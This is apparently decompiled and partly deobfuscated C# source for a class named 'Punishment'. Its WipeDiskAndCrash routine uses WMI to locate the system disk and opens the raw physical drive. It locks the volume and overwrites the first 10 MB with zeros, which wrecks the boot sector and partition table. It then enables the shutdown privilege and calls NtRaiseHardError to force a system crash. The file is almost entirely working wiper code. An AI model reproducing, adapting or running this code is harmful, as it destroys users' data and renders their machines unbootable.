using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using System.Management;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;
using Microsoft.Win32.SafeHandles;

// Token: 0x02000010 RID: 16
public static class Punishment  // was 65842B2D
{
	// Token: 0x06000084 RID: 132
	[DllImport("kernel32.dll", CharSet = CharSet.Auto, EntryPoint = "CreateFile", SetLastError = true)]
	private static extern SafeFileHandle CreateFile(string fileName, uint desiredAccess, uint shareMode, IntPtr securityAttributes, uint creationDisposition, uint flagsAndAttributes, IntPtr templateFile);  // was F181F2A7

	// Token: 0x06000085 RID: 133
	[DllImport("kernel32.dll", EntryPoint = "DeviceIoControl", SetLastError = true)]
	private static extern bool DeviceIoControl(SafeFileHandle device, uint ioControlCode, IntPtr inBuffer, uint inBufferSize, IntPtr outBuffer, uint outBufferSize, ref uint bytesReturned, IntPtr overlapped);  // was 55B21705

	// Token: 0x06000086 RID: 134
	[DllImport("ntdll.dll", EntryPoint = "RtlAdjustPrivilege")]
	private static extern uint RtlAdjustPrivilege(int privilege, bool enable, bool currentThread, out bool wasEnabled);  // was 5D244214

	// Token: 0x06000087 RID: 135
	[DllImport("ntdll.dll", EntryPoint = "NtRaiseHardError")]
	private static extern uint NtRaiseHardError(uint errorStatus, uint numberOfParameters, uint unicodeStringParameterMask, IntPtr parameters, uint responseOption, out uint response);  // was 6538E33A

	// Token: 0x06000088 RID: 136 RVA: 0x001705F0 File Offset: 0x0016E9F0
	public static void WipeDiskAndCrash()  // was E29FDA2B
	{
		try
		{
			int diskIndex = Punishment.GetSystemDiskIndex();
			SafeFileHandle diskHandle = Punishment.CreateFile(CallProxy.Targets[436 /*String.Format*/]("\\\\.\\PhysicalDrive{0}", diskIndex), 3221225472U, 3U, CallProxy.Targets[243 /*IntPtr.Zero*/](), 3U, 0U, CallProxy.Targets[243 /*IntPtr.Zero*/]());
			if (!CallProxy.Targets[248 /*SafeHandle.IsInvalid*/](diskHandle))
			{
				uint bytesReturned = 0U;
				Punishment.DeviceIoControl(diskHandle, 589848U, CallProxy.Targets[243 /*IntPtr.Zero*/](), 0U, CallProxy.Targets[243 /*IntPtr.Zero*/](), 0U, ref bytesReturned, CallProxy.Targets[243 /*IntPtr.Zero*/]());
				Punishment.DeviceIoControl(diskHandle, 589844U, CallProxy.Targets[243 /*IntPtr.Zero*/](), 0U, CallProxy.Targets[243 /*IntPtr.Zero*/](), 0U, ref bytesReturned, CallProxy.Targets[243 /*IntPtr.Zero*/]());
				using (FileStream diskStream = CallProxy.Targets[339 /*new FileStream(handle)*/](diskHandle, FileAccess.Write))
				{
					byte[] zeros = new byte[10485760];
					CallProxy.Targets[162 /*Stream.Seek*/](diskStream, 0L, SeekOrigin.Begin);
					CallProxy.Targets[461 /*Stream.Write*/](diskStream, zeros, 0, zeros.Length);
					CallProxy.Targets[121 /*Stream.Flush*/](diskStream);
				}
				HandleShim.Close(diskHandle);
			}
		}
		catch
		{
		}
		Action crashAction;
		if ((crashAction = Punishment.LambdaCache.<>9__11_0) == null)
		{
			crashAction = (Punishment.LambdaCache.<>9__11_0 = CallProxy.Targets[284 /*new Action*/](Punishment.LambdaCache.<>9, ldftn(RaiseHardError)));
		}
		ActionShim.Invoke(crashAction);
	}

	// Token: 0x06000089 RID: 137 RVA: 0x001707CC File Offset: 0x0016EBCC
	private static int GetSystemDiskIndex()  // was 6D038916
	{
		try
		{
			string systemDrive = CallProxy.Targets[37 /*Substring*/](CallProxy.Targets[409 /*Environment.GetFolderPath*/](Environment.SpecialFolder.System), 0, 2);
			using (ManagementObjectSearcher partitionSearcher = CallProxy.Targets[196 /*new ManagementObjectSearcher*/](CallProxy.Targets[39 /*Concat3*/]("ASSOCIATORS OF {Win32_LogicalDisk.DeviceID='", systemDrive, "'} WHERE ResultClass=Win32_DiskPartition")))
			{
				using (IEnumerator<ManagementObject> partitions = CallProxy.Targets[314 /*searcher.Get*/](partitionSearcher).Cast<ManagementObject>().GetEnumerator())
				{
					while (EnumeratorShim.MoveNext(partitions))
					{
						ManagementObject partition = partitions.Current;
						using (ManagementObjectSearcher driveSearcher = CallProxy.Targets[196 /*new ManagementObjectSearcher*/](CallProxy.Targets[436 /*String.Format*/]("ASSOCIATORS OF {{Win32_DiskPartition.DeviceID='{0}'}} WHERE ResultClass=Win32_DiskDrive", CallProxy.Targets[190 /*WMI indexer*/](partition, "DeviceID"))))
						{
							using (IEnumerator<ManagementObject> drives = CallProxy.Targets[314 /*searcher.Get*/](driveSearcher).Cast<ManagementObject>().GetEnumerator())
							{
								if (EnumeratorShim.MoveNext(drives))
								{
									return ConvertShim.ToInt32(ManagementObjectShim.GetProperty(drives.Current, "Index"));
								}
							}
						}
					}
				}
			}
		}
		catch
		{
		}
		return 0;
	}

	// Token: 0x04000090 RID: 144
	private const uint GenericRead = 2147483648U;  // was 85851EB0

	// Token: 0x04000091 RID: 145
	private const uint GenericWrite = 1073741824U;  // was A826B0AE

	// Token: 0x04000092 RID: 146
	private const uint FileShareRead = 1U;  // was BE3C9111

	// Token: 0x04000093 RID: 147
	private const uint FileShareWrite = 2U;  // was 9D247828

	// Token: 0x04000094 RID: 148
	private const uint OpenExisting = 3U;  // was 902DEE34

	// Token: 0x04000095 RID: 149
	private const uint FsctlLockVolume = 589848U;  // was 5299642B

	// Token: 0x04000096 RID: 150
	private const uint FsctlOplockBreakNotify = 589844U;  // was 6A147F3B

	// Token: 0x02000011 RID: 17
	[CompilerGenerated]
	[Serializable]
	private sealed class LambdaCache  // was F008F228
	{
		// Token: 0x0600008B RID: 139 RVA: 0x0016BE04 File Offset: 0x0016A204
		public LambdaCache()  // was F008F228
		{
			CallProxy.Targets[324 /*object..ctor*/](this);
		}

		// Token: 0x0600008C RID: 140 RVA: 0x001709C0 File Offset: 0x0016EDC0
		internal void RaiseHardError()  // was 9C08F4A5
		{
			bool wasEnabled;
			Punishment.RtlAdjustPrivilege(19, true, false, out wasEnabled);
			uint response;
			Punishment.NtRaiseHardError(3221225506U, 0U, 0U, CallProxy.Targets[243 /*IntPtr.Zero*/](), 6U, out response);
		}

		// Token: 0x04000097 RID: 151
		public static readonly Punishment.LambdaCache <>9 = new Punishment.LambdaCache();

		// Token: 0x04000098 RID: 152
		public static Action <>9__11_0;
	}
}
